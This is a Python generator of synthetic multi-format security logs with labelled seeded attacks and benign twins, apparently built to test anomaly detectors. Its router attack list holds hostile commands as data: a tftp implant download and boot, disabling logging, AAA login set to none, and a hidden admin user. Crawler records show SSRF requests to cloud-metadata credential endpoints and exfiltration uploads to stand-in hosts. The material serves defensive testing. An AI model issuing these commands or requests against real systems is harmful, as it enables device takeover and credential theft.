"""v12 (Claude, Day 4 3 AM reply, 2026-12-03): five synthetic sources in formats Umbra has
NO parser for, each with seeded attacks (several exploit variants per
sub-technique), legitimate twins, and ground-truth labels kept apart from
the raw text. Used to prove the unknown-source path (infer.py) and the
source-agnostic detectors (agnostic.py) end to end.

Formats (all real public layouts; the lines are synthetic):
  vpcflow     AWS VPC Flow Logs, default version-2 format, space
              separated, NO header (AWS docs: "Flow log record examples")
  fortigate   FortiGate traffic log, key=value (date= time= devname=
              srcip= dstip= dstport= proto= action= sentbyte= rcvdbyte=)
  netdev      router/switch audit over RFC 5424 syslog with a key=value
              message (user= cmd= result= src= chg=)
  github      GitHub organization audit log JSON (@timestamp in ms,
              action, actor, org, repo, user, user_agent, ...)
  crawler     a web crawler's own fetch log, JSON lines (worker, method,
              url, status, req_bytes, resp_bytes, dst)

Labels: [{"source", "entity", "day", "sub", "tactic", "variant",
"evasive"}]. "evasive" marks variants built to sit under the frozen
thresholds; they are expected misses and are reported as such.
Determinism: random.Random(seed) per source, fixed iteration order.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 11, 20, tzinfo=timezone.utc)
DAYS = 10            # days 0-6 baseline (train), 7-9 detection (test)
TEST_DAYS = (7, 8, 9)


def _t(day: int, sec: float) -> datetime:
    return BASE + timedelta(days=day, seconds=sec)


def _day(day: int) -> str:
    return (BASE + timedelta(days=day)).strftime("%Y-%m-%d")

# ------------------------------------------------------------ network


def _net_world(rng, src_count=40):
    hosts = [f"10.0.{1 + i // 50}.{10 + i % 50}" for i in range(src_count)]
    internal_svcs = [("10.0.9.1", 443), ("10.0.9.2", 5432), ("10.0.0.2", 53), ("10.0.9.3", 8080)]
    popular_ext = [("52.94.1.10", 443), ("142.250.1.5", 443), ("151.101.1.69", 443), ("13.107.4.50", 443)]
    return hosts, internal_svcs, popular_ext


def gen_network_flows(seed: int) -> tuple:
    """Flow tuples for both network formats: (epoch, src, dst, sport,
    dport, proto, pkts, bytes, action). Returns (flows, labels)."""
    rng = random.Random(seed)
    hosts, svcs, ext = _net_world(rng)
    flows, labels = [], []
    scanner, backup, monitor = "10.0.8.8", "10.0.7.7", "10.0.5.5"
    for d in range(DAYS):
        for h in hosts:
            for _ in range(rng.randint(25, 45)):
                dst, port = rng.choice(svcs + ext)
                t = _t(d, rng.uniform(8 * 3600, 19 * 3600)).timestamp()
                b = int(rng.lognormvariate(9, 1.2))
                flows.append((t, h, dst, rng.randint(32768, 60999), port, 6, max(1, b // 900), b, "ACCEPT"))
            # Benign novelty: software update / CDN rotation to a new
            # external IP (so first-seen alone is noisy, as in life).
            if rng.random() < 0.15:
                nd = f"23.{rng.randint(32, 63)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
                for _ in range(rng.randint(1, 4)):
                    t = _t(d, rng.uniform(0, 86400)).timestamp()
                    flows.append((t, h, nd, rng.randint(32768, 60999), 443, 6, 40, 30000, "ACCEPT"))
        # Twin 1: authorised vulnerability scanner sweeps the subnet daily.
        for k in range(120):
            t = _t(d, 2 * 3600 + k * 7).timestamp()
            flows.append((t, scanner, f"10.0.{1 + k // 50}.{10 + k % 50}", 40000 + k, 22, 6, 2, 120,
                          "ACCEPT" if k % 3 else "REJECT"))
        # Twin 2: nightly backup, ~5 GB to one external archive host.
        flows.append((_t(d, 1 * 3600).timestamp(), backup, "54.231.0.9", 50001, 443, 6, 3_600_000,
                      int(5e9 * rng.uniform(0.9, 1.1)), "ACCEPT"))
        # Twin 3: monitoring agent heartbeats every 60 s to a SaaS endpoint
        # that half the fleet also talks to (popular, so not rare).
        for k in range(0, 86400, 60):
            flows.append((_t(d, k).timestamp(), monitor, "52.94.1.10", 51000, 443, 6, 4, 600, "ACCEPT"))
    # Hard benign (unlabelled, realistic false-positive bait, test days):
    # a legit 700 MB upload to a new vendor FTP; a personal-app heartbeat
    # to a unique IP every 90 s; a developer's one-off nmap of a lab box.
    flows.append((_t(8, 15 * 3600).timestamp(), hosts[2], "198.51.100.140", 50600, 21, 6, 500_000,
                  700_000_000, "ACCEPT"))
    t = 0.0
    while t < 80000:
        t += 90 * rng.uniform(0.95, 1.05)
        flows.append((_t(9, t).timestamp(), hosts[9], "203.0.113.77", 53100, 443, 6, 3, 400, "ACCEPT"))
    for p in range(1, 80):
        flows.append((_t(9, 14 * 3600 + p).timestamp(), hosts[30], "10.0.9.3", 46000, p, 6, 1, 60,
                      "ACCEPT" if p in (22, 80) else "REJECT"))
    # ---------------------------------------------------------- attacks
    def lab(ent, d, sub, tac, var, ev=False):
        labels.append({"entity": ent, "day": _day(d), "sub": sub, "tactic": tac, "variant": var,
                       "evasive": ev})
    # T1046 Network Service Discovery: vertical, horizontal, slow.
    a = hosts[3]
    for p in range(1, 400):
        flows.append((_t(7, 10 * 3600 + p * 0.5).timestamp(), a, "10.0.9.2", 45000, p, 6, 1, 60,
                      "REJECT" if p not in (22, 443, 5432) else "ACCEPT"))
    lab(a, 7, "T1046", "Discovery", "vertical_400_ports")
    a = hosts[11]
    for k in range(200):
        flows.append((_t(8, 13 * 3600 + k).timestamp(), a, f"10.0.{1 + k // 50}.{10 + k % 50}", 45001, 445,
                      6, 1, 60, "REJECT" if k % 4 else "ACCEPT"))
    lab(a, 8, "T1046", "Discovery", "horizontal_smb_200_hosts")
    a = hosts[19]
    for p in (21, 22, 23, 25, 80, 110, 139, 443, 445, 1433, 3306, 3389, 5900, 8080, 8443, 9200):
        flows.append((_t(9, 9 * 3600 + p * 60).timestamp(), a, "10.0.9.3", 45002, p, 6, 1, 60, "REJECT"))
    lab(a, 9, "T1046", "Discovery", "slow_16_ports", ev=True)
    # T1071.001 Web Protocols C2 beacon to a rare external host.
    for var, h_i, d, period, jit in (("beacon_300s_jit5", 5, 7, 300, 0.05),
                                     ("beacon_60s_jit20", 23, 8, 60, 0.20),
                                     ("beacon_1800s_jit10", 31, 9, 1800, 0.10),
                                     ("beacon_600s_jit60", 37, 9, 600, 0.60)):
        a = hosts[h_i]
        c2 = f"185.220.{100 + h_i}.{7 + d}"
        t = 0.0
        while t < 86400 - period:
            t += period * rng.uniform(1 - jit, 1 + jit)
            flows.append((_t(d, t).timestamp(), a, c2, 52000, 443, 6, 6, 900 + rng.randint(0, 80), "ACCEPT"))
        lab(a, d, "T1071.001", "Command and Control", var, ev=(jit >= 0.5))
    # T1048.003 Exfiltration over unencrypted non-C2 protocol, and a
    # chunked variant that stays under the per-day floor.
    a = hosts[7]
    flows.append((_t(8, 23 * 3600).timestamp(), a, "45.137.21.9", 50500, 21, 6, 900_000, 2_400_000_000, "ACCEPT"))
    lab(a, 8, "T1048.003", "Exfiltration", "ftp_burst_2_4GB")
    a = hosts[15]
    for k in range(12):
        flows.append((_t(9, 3600 + k * 600).timestamp(), a, "91.219.236.12", 50501, 8081, 6, 70_000,
                      90_000_000, "ACCEPT"))
    lab(a, 9, "T1048.003", "Exfiltration", "chunked_12x90MB_port8081")
    a = hosts[27]
    for k in range(8):
        flows.append((_t(9, 7200 + k * 3600).timestamp(), a, "103.75.11.4", 50502, 443, 6, 5000,
                      40_000_000, "ACCEPT"))
    lab(a, 9, "T1048.002", "Exfiltration", "slow_https_8x40MB", ev=True)
    flows.sort(key=lambda f: (f[0], f[1], f[2], f[4]))
    return flows, labels


def render_vpcflow(flows: list) -> str:
    out = []
    for t, s, d, sp, dp, pr, pk, b, act in flows:
        out.append(f"2 123456789010 eni-0a1b2c3d4e5f60718 {s} {d} {sp} {dp} {pr} {pk} {b} "
                   f"{int(t)} {int(t) + 60} {act} OK")
    out.insert(len(out) // 2, "2 123456789010 eni-0a1b2c3d4e5f60718 - - - - - - - 1795000000 1795000060 - NODATA")
    return "\n".join(out) + "\n"


def render_fortigate(flows: list) -> str:
    out = []
    for i, (t, s, d, sp, dp, pr, pk, b, act) in enumerate(flows):
        dt = datetime.fromtimestamp(t, tz=timezone.utc)
        a = "accept" if act == "ACCEPT" else "deny"
        out.append(f'date={dt:%Y-%m-%d} time={dt:%H:%M:%S} devname="FGT-EDGE-01" devid="FGT60F0000000001" '
                   f'logid="0000000013" type="traffic" subtype="forward" level="notice" vd="root" '
                   f'srcip={s} srcport={sp} srcintf="lan" dstip={d} dstport={dp} dstintf="wan1" '
                   f'sessionid={100000 + i} proto={pr} action="{a}" policyid=12 service="tcp/{dp}" '
                   f'duration=60 sentbyte={b} rcvdbyte={b // 7} sentpkt={pk} rcvdpkt={max(1, pk // 2)}')
    return "\n".join(out) + "\n"

# ------------------------------------------------------------ netdev


_BENIGN_CMDS = ["show running-config", "show interfaces status", "show ip route", "show logging",
                "show version", "show vlan brief", "ping 10.0.9.1", "show ip bgp summary",
                "interface Gi1/0/12 description desk-4b", "show mac address-table"]


def gen_netdev(seed: int) -> tuple:
    rng = random.Random(seed)
    admins = ["netops1", "netops2", "netops3", "noc-bot"]
    devices = ["core-sw1", "core-sw2", "edge-rtr1", "dist-sw4"]
    lines, labels = [], []

    def line(d, sec, dev, kv):
        ts = _t(d, sec).strftime("%Y-%m-%dT%H:%M:%SZ")
        body = " ".join(f'{k}="{v}"' if " " in str(v) else f"{k}={v}" for k, v in kv)
        lines.append((d, sec, dev, f"<189>1 {ts} {dev} netaudit - - - {body}"))

    for d in range(DAYS):
        for a in admins:
            src = f"10.0.3.{10 + admins.index(a)}"
            line(d, rng.uniform(8, 9) * 3600, rng.choice(devices),
                 [("event", "login"), ("user", a), ("result", "success"), ("src", src)])
            if rng.random() < 0.3:
                line(d, rng.uniform(8, 9) * 3600, rng.choice(devices),
                     [("event", "login"), ("user", a), ("result", "fail"), ("src", src)])
            for _ in range(rng.randint(8, 20)):
                line(d, rng.uniform(9, 18) * 3600, rng.choice(devices),
                     [("event", "command"), ("user", a), ("cmd", rng.choice(_BENIGN_CMDS)),
                      ("result", "success"), ("src", src), ("chg", "-")])
        # Twin: the SAME risky commands, under a change ticket.
        if d in (3, 8):
            for c in ("no logging host 10.0.9.50", "monitor session 1 destination interface Gi1/0/48",
                      "username backup-svc privilege 15 secret 5 $1$x$y"):
                line(d, 20 * 3600 + len(c), "core-sw2",
                     [("event", "command"), ("user", "netops2"), ("cmd", c), ("result", "success"),
                      ("src", "10.0.3.11"), ("chg", f"CHG{4400 + d}")])

    # Hard benign: an emergency change at 02:00 with no ticket (filed
    # the next morning), the classic legitimate RULE false positive.
    line(9, 2 * 3600, "core-sw2", [("event", "command"), ("user", "netops2"),
                                   ("cmd", "no logging host 10.0.9.51"), ("result", "success"),
                                   ("src", "10.0.3.11"), ("chg", "-")])

    def lab(ent, d, sub, tac, var, ev=False):
        labels.append({"entity": ent, "day": _day(d), "sub": sub, "tactic": tac, "variant": var,
                       "evasive": ev})
    attacks = [
        (7, "netops3", "edge-rtr1", "no logging host 10.0.9.50", "T1686", "Impair Defenses", "no_logging_host"),
        (7, "netops3", "edge-rtr1", "no ip access-group MGMT-IN in", "T1686", "Impair Defenses", "remove_acl"),
        (8, "netops1", "core-sw1", "logging buffered 4096 informational ; no logging trap", "T1686",
         "Impair Defenses", "no_logging_trap"),
        (8, "netops1", "core-sw1", "copy tftp://198.51.100.23/c2960-implant.bin flash:", "T1601.001",
         "Stealth", "tftp_image_copy"),
        (9, "netops1", "core-sw1", "boot system flash:c2960-implant.bin", "T1601.001", "Stealth", "boot_system"),
        (8, "netops3", "dist-sw4", "monitor session 1 destination remote vlan 999", "T1020.001",
         "Exfiltration", "rspan_mirror"),
        (9, "netops3", "dist-sw4", "monitor capture CAP interface Gi1/0/1 both ; monitor capture CAP start",
         "T1040", "Credential Access", "epc_capture"),
        (9, "netops1", "edge-rtr1", "aaa authentication login default none", "T1556.004", "Credential Access",
         "aaa_none"),
        (7, "netops3", "edge-rtr1", "username svc-hidden privilege 15 secret 0 Winter2026", "T1136.001",
         "Persistence", "priv15_local_user"),
        (9, "netops3", "edge-rtr1", "ip nat inside source static tcp 10.0.9.2 5432 203.0.113.7 15432",
         "T1599.001", "Stealth", "static_nat_pinhole"),
        (8, "netops1", "core-sw1", "snmp-server community pub1ic RW", "T1098", "Persistence",
         "snmp_rw_community"),
    ]
    for d, user, dev, cmd, sub, tac, var in attacks:
        line(d, 22 * 3600 + len(cmd), dev, [("event", "command"), ("user", user), ("cmd", cmd),
                                            ("result", "success"), ("src", "10.0.3.99"), ("chg", "-")])
        lab(user, d, sub, tac, var)
    # T1110.001 brute force on a device login from one source; and a
    # low-and-slow variant under the per-day bar.
    for k in range(40):
        line(8, 3 * 3600 + k * 5, "edge-rtr1", [("event", "login"), ("user", "admin"), ("result", "fail"),
                                                ("src", "203.0.113.50")])
    lab("admin", 8, "T1110.001", "Credential Access", "device_brute_40")
    for k in range(9):
        line(9, k * 3600, "edge-rtr1", [("event", "login"), ("user", "admin"), ("result", "fail"),
                                        ("src", "203.0.113.51")])
    lab("admin", 9, "T1110.001", "Credential Access", "device_brute_slow_9", ev=True)
    lines.sort(key=lambda x: (x[0], x[1], x[2], x[3]))
    return "\n".join(x[3] for x in lines) + "\n", labels

# ------------------------------------------------------------ github


def gen_github(seed: int) -> tuple:
    rng = random.Random(seed)
    org = "acme-corp"
    devs = [f"dev{i:02d}" for i in range(30)]
    owner, ci = "org-owner1", "ci-bot"
    repos = [f"svc-{i:02d}" for i in range(60)]
    ev, labels = [], []

    def e(d, sec, action, actor, **kw):
        t = _t(d, sec)
        rec = {"@timestamp": int(t.timestamp() * 1000), "_document_id": f"d{len(ev):07d}", "action": action,
               "actor": actor, "actor_id": 1000 + len(actor),
               "org": org, "user_agent": "git/2.47.0" if action == "git.clone" else "Mozilla/5.0",
               "created_at": int(t.timestamp() * 1000), "operation_type": kw.pop("op", "access")}
        rec.update(kw)
        ev.append((d, sec, rec))

    for d in range(DAYS):
        for u in devs:
            for _ in range(rng.randint(0, 4)):
                e(d, rng.uniform(9, 18) * 3600, "git.clone", u, repo=f"{org}/{rng.choice(repos)}",
                  transport_protocol_name="ssh", op="access")
            if rng.random() < 0.2:
                e(d, rng.uniform(9, 18) * 3600, "pull_request.create", u, repo=f"{org}/{rng.choice(repos)}",
                  op="create")
        for k in range(rng.randint(55, 65)):  # Twin: CI clones nearly every repo daily
            e(d, 3600 + k * 30, "git.clone", ci, repo=f"{org}/{repos[k % len(repos)]}",
              transport_protocol_name="https", op="access")
        if d % 2 == 0:  # Twin: the owner routinely manages membership
            nu = f"new{d:02d}"
            e(d, 10 * 3600, "org.add_member", owner, user=nu, op="create")
            e(d, 10 * 3600 + 60, "org.update_member", owner, user=nu, permission="admin" if d == 4 else "read",
              op="modify")
            e(d, 10 * 3600 + 120, "public_key.create", owner, repo=f"{org}/{repos[d]}", op="create")

    # Hard benign: a new hire (no baseline) clones 35 repos on day one
    # at 10:00; a team lead (not the owner) promotes a member at 11:00.
    for k in range(35):
        e(8, 10 * 3600 + k * 40, "git.clone", "newhire01", repo=f"{org}/{repos[k]}",
          transport_protocol_name="ssh", op="access")
    e(9, 11 * 3600, "org.update_member", "dev02", user="dev03", permission="admin", op="modify")

    def lab(ent, d, sub, tac, var, evv=False):
        labels.append({"entity": ent, "day": _day(d), "sub": sub, "tactic": tac, "variant": var,
                       "evasive": evv})
    # T1098.003 Additional cloud roles: a dev grants itself / a sock admin.
    e(7, 21 * 3600, "org.update_member", "dev07", user="dev07", permission="admin", op="modify")
    lab("dev07", 7, "T1098.003", "Persistence", "self_promote_admin")
    e(8, 2 * 3600, "org.add_member", "dev12", user="contractor-x", op="create")
    e(8, 2 * 3600 + 30, "org.update_member", "dev12", user="contractor-x", permission="admin", op="modify")
    lab("dev12", 8, "T1098.003", "Persistence", "add_then_promote_outsider")
    # T1098.001 Additional cloud credentials: PAT and deploy key.
    e(8, 3 * 3600, "personal_access_token.request_created", "dev12", op="create")
    e(8, 3 * 3600 + 20, "public_key.create", "dev12", repo=f"{org}/svc-03", op="create")
    lab("dev12", 8, "T1098.001", "Persistence", "pat_plus_deploy_key")
    # T1213.003 Data from code repositories: bulk clone, and a slow one.
    for k in range(60):
        e(9, 1 * 3600 + k * 20, "git.clone", "dev21", repo=f"{org}/{repos[k]}", transport_protocol_name="https",
          op="access")
    lab("dev21", 9, "T1213.003", "Collection", "bulk_clone_60")
    for k in range(40):
        e(8, 14 * 3600 + k * 15, "repo.download_zip", "dev05", repo=f"{org}/{repos[k]}", op="access")
    lab("dev05", 8, "T1213.003", "Collection", "bulk_zip_40")
    for k in range(9):
        e(9, 9 * 3600 + k * 3000, "git.clone", "dev14", repo=f"{org}/{repos[50 - k]}", transport_protocol_name="ssh",
          op="access")
    lab("dev14", 9, "T1213.003", "Collection", "slow_clone_9", evv=True)
    # Disable or modify cloud logs (v19.2 T1685.002, was T1562.008) and
    # disable security tools (v19.2 T1685, was T1562.001); v14 P-ATTACKIDS-2.
    e(9, 22 * 3600, "audit_log_streaming.destroy", "dev07", op="remove")
    lab("dev07", 9, "T1685.002", "Impair Defenses", "audit_stream_destroy")
    e(9, 22 * 3600 + 60, "hook.destroy", "dev07", repo=f"{org}/svc-01", op="remove")
    lab("dev07", 9, "T1685.002", "Impair Defenses", "siem_webhook_destroy")
    e(8, 5 * 3600, "secret_scanning.disable", "dev12", op="modify")
    lab("dev12", 8, "T1685", "Impair Defenses", "secret_scanning_disable")
    # T1485 Data destruction and T1531 account access removal (no subs).
    for k in range(12):
        e(9, 23 * 3600 + k * 10, "repo.destroy", "dev21", repo=f"{org}/{repos[k]}", op="remove")
    lab("dev21", 9, "T1485", "Impact", "mass_repo_destroy_12")
    for k in range(10):
        e(9, 23 * 3600 + 300 + k * 10, "org.remove_member", "dev21", user=devs[k], op="remove")
    lab("dev21", 9, "T1531", "Impact", "mass_remove_10")
    ev.sort(key=lambda x: (x[0], x[1], x[2]["_document_id"]))
    return "\n".join(json.dumps(r, sort_keys=True) for _d, _s, r in ev) + "\n", labels

# ------------------------------------------------------------ crawler


def gen_crawler(seed: int) -> tuple:
    rng = random.Random(seed)
    workers = [f"crawl-{i:02d}" for i in range(8)]
    sites = [f"site{i:03d}.example.org" for i in range(400)]
    lines, labels = [], []

    def rec(d, sec, w, method, url, status, req_b, resp_b, dst):
        t = _t(d, sec)
        lines.append((d, sec, w, json.dumps({"ts": t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{int(sec * 1000) % 1000:03d}Z",
                                              "worker": w, "method": method, "url": url, "status": status,
                                              "req_bytes": req_b, "resp_bytes": resp_b, "dst": dst,
                                              "ua": "AcmeCrawler/2.3 (+https://acme.example/bot)"},
                                             sort_keys=True)))
    for d in range(DAYS):
        for w in workers:
            for k in range(rng.randint(250, 350)):
                s = rng.choice(sites)
                rec(d, rng.uniform(0, 86400), w, "GET", f"https://{s}/{rng.choice(['', 'about', 'news', 'p/' + str(k)])}",
                    rng.choice([200] * 9 + [404, 301]), 420, int(rng.lognormvariate(10, 1)),
                    f"93.184.{rng.randint(0, 255)}.{rng.randint(1, 254)}")
            # Twin: hourly robots.txt refresh of the same frontier host.
            for h in range(24):
                rec(d, h * 3600 + 5, w, "GET", "https://frontier.acme.example/robots.txt", 200, 300, 900, "198.18.0.10")
            # Twin: results upload to the crawler's own API (all workers).
            for k in range(6):
                rec(d, k * 14400 + 40, w, "POST", "https://ingest.acme.example/v1/batch", 202, 8_000_000,
                    200, "198.18.0.20")

    # Hard benign: a new RSS feed added on day 8, polled every 15 min by
    # one worker (periodic, rare host: beacon-shaped and legitimate).
    for d in (8, 9):
        for k in range(96):
            rec(d, k * 900 + 3, "crawl-01", "GET", "https://news.newsite-feed.example/rss.xml", 200, 410, 20000,
                "192.0.2.80")

    def lab(ent, d, sub, tac, var, ev=False):
        labels.append({"entity": ent, "day": _day(d), "sub": sub, "tactic": tac, "variant": var, "evasive": ev})
    # T1552.005 Cloud instance metadata API via the crawler (SSRF).
    rec(7, 30000, "crawl-03", "GET", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", 200,
        400, 1200, "169.254.169.254")
    rec(7, 30010, "crawl-03", "GET", "http://169.254.169.254/latest/meta-data/iam/security-credentials/crawler-role",
        200, 400, 1500, "169.254.169.254")
    lab("crawl-03", 7, "T1552.005", "Credential Access", "imds_v1_creds")
    rec(9, 40000, "crawl-06", "GET", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        200, 400, 900, "169.254.169.254")
    lab("crawl-06", 9, "T1552.005", "Credential Access", "gce_metadata_token")
    # T1567.002 / T1567.003 Exfiltration over web service.
    rec(8, 50000, "crawl-05", "PUT", "https://exfil-drop-77.s3.amazonaws.com/a.tar", 200, 350_000_000, 300, "52.217.1.1")
    lab("crawl-05", 8, "T1567.002", "Exfiltration", "s3_put_350MB")
    for k in range(5):
        rec(9, 60000 + k * 60, "crawl-02", "POST", "https://pastebin.com/api/api_post.php", 200, 2_000_000, 120,
            "104.20.67.143")
    lab("crawl-02", 9, "T1567.003", "Exfiltration", "pastebin_5x2MB")
    rec(9, 61000, "crawl-07", "POST", "https://files.unknown-host.example/up", 200, 60_000_000, 120, "203.0.113.200")
    lab("crawl-07", 9, "T1567", "Exfiltration", "rare_host_post_60MB")
    # T1071.001 beacon from a compromised worker to a rare host.
    t = 0.0
    while t < 86000:
        t += 120 * rng.uniform(0.9, 1.1)
        rec(8, t, "crawl-04", "GET", "https://cdn-assets-77.example.net/pixel.gif", 200, 380, 43, "198.51.100.77")
    lab("crawl-04", 8, "T1071.001", "Command and Control", "beacon_120s_jit10")
    lines.sort(key=lambda x: (x[0], x[1], x[2], x[3]))
    return "\n".join(x[3] for x in lines) + "\n", labels


def all_sources(seed: int = 20261205) -> dict:
    flows, nlab = gen_network_flows(seed)
    nd, ndl = gen_netdev(seed + 1)
    gh, ghl = gen_github(seed + 2)
    cr, crl = gen_crawler(seed + 3)
    return {"vpcflow": (render_vpcflow(flows), nlab),
            "fortigate": (render_fortigate(flows), nlab),
            "netdev": (nd, ndl), "github": (gh, ghl), "crawler": (cr, crl)}
